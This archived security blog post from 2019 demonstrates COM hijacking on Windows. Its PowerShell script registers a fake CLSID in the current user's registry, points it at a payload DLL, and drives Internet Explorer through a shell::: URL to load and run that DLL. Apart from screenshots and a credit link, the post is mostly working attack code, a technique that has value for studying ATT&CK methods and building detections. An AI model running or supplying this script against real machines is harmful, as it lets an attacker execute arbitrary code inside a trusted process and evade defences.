---
title: comijack2
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/comhijack2.html
published_at: '2019-06-18'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- windows
- ATT&CK
summary: 视频演示： 12"C:\Program Files\Internet Explorer\iexplore.exe" shell:::{55555555-5555-5555-5555-555555555555}C:\Windows\explorer.exe
  shell:::{55555555-5555-5555-5555...
license: 版权归原作者所有
content_hash: sha256:4b6f6ae351c0d5b759403a7700563930c4fbefeccd83c47acb7f68401fe4a2a5
---

> **原文标题**：comijack2
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/comhijack2.html>
> **发布日期**：2019-06-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 视频演示：

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/7D3E0FDABCDF1B9D1A89AA360C247DBA.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/7CECB8C599BF805C768A24A6009B667E.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/F99D2F41478BEACFB8941A94D0CA7AA4.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/F18F428B084AAF71FBF30D64C7D1AAB5.jpg)

```stylus
"C:\Program Files\Internet Explorer\iexplore.exe" shell:::{55555555-5555-5555-5555-555555555555}
C:\Windows\explorer.exe shell:::{55555555-5555-5555-5555-555555555555}
```

```stylus
shell:::{55555555-5555-5555-5555-555555555555}
```

```stylus
$CLSID = "55555555-5555-5555-5555-555555555555"
Remove-Item -Recurse -Force -Path "HKCU:\Software\Classes\CLSID\{$CLSID}" -ErrorAction SilentlyContinue
$payload = "C:\Users\demon\Desktop\mbox.dll"
New-Item -Path "HKCU:\Software\Classes\CLSID" -ErrorAction SilentlyContinue | Out-Null
New-Item -Path "HKCU:\Software\Classes\CLSID\{$CLSID}" | Out-Null
New-Item -Path "HKCU:\Software\Classes\CLSID\{$CLSID}\InProcServer32" | Out-Null
New-Item -Path "HKCU:\Software\Classes\CLSID\{$CLSID}\ShellFolder" | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\CLSID\{$CLSID}\InProcServer32" -Name "(default)" -Value $Payload | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\CLSID\{$CLSID}\InProcServer32" -Name "ThreadingModel" -Value "Apartment" | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\CLSID\{$CLSID}\InProcServer32" -Name "LoadWithoutCOM" -Value "" | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\CLSID\{$CLSID}\ShellFolder" -Name "HideOnDesktop" -Value "" | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\CLSID\{$CLSID}\ShellFolder" -Name "Attributes" -Value 0xf090013d -PropertyType DWORD | Out-Null
# force iexplore to load the malicious DLL and execute it
$shellWinGuid = [System.Guid]::Parse("{9BA05972-F6A8-11CF-A442-00A0C90A8F39}")
$typeShwin = [System.Type]::GetTypeFromCLSID($shellWinGuid)
$shwin = [System.Activator]::CreateInstance($typeShwin) | ? {$_.fullname -match 'iexplore'} | Select-Object -First 1
$shWin.Navigate2("shell:::{$CLSID}", 2048)
```

<https://ired.team/offensive-security/code-execution/forcing-iexplore.exe-to-load-a-malicious-dll-via-com-abuse>
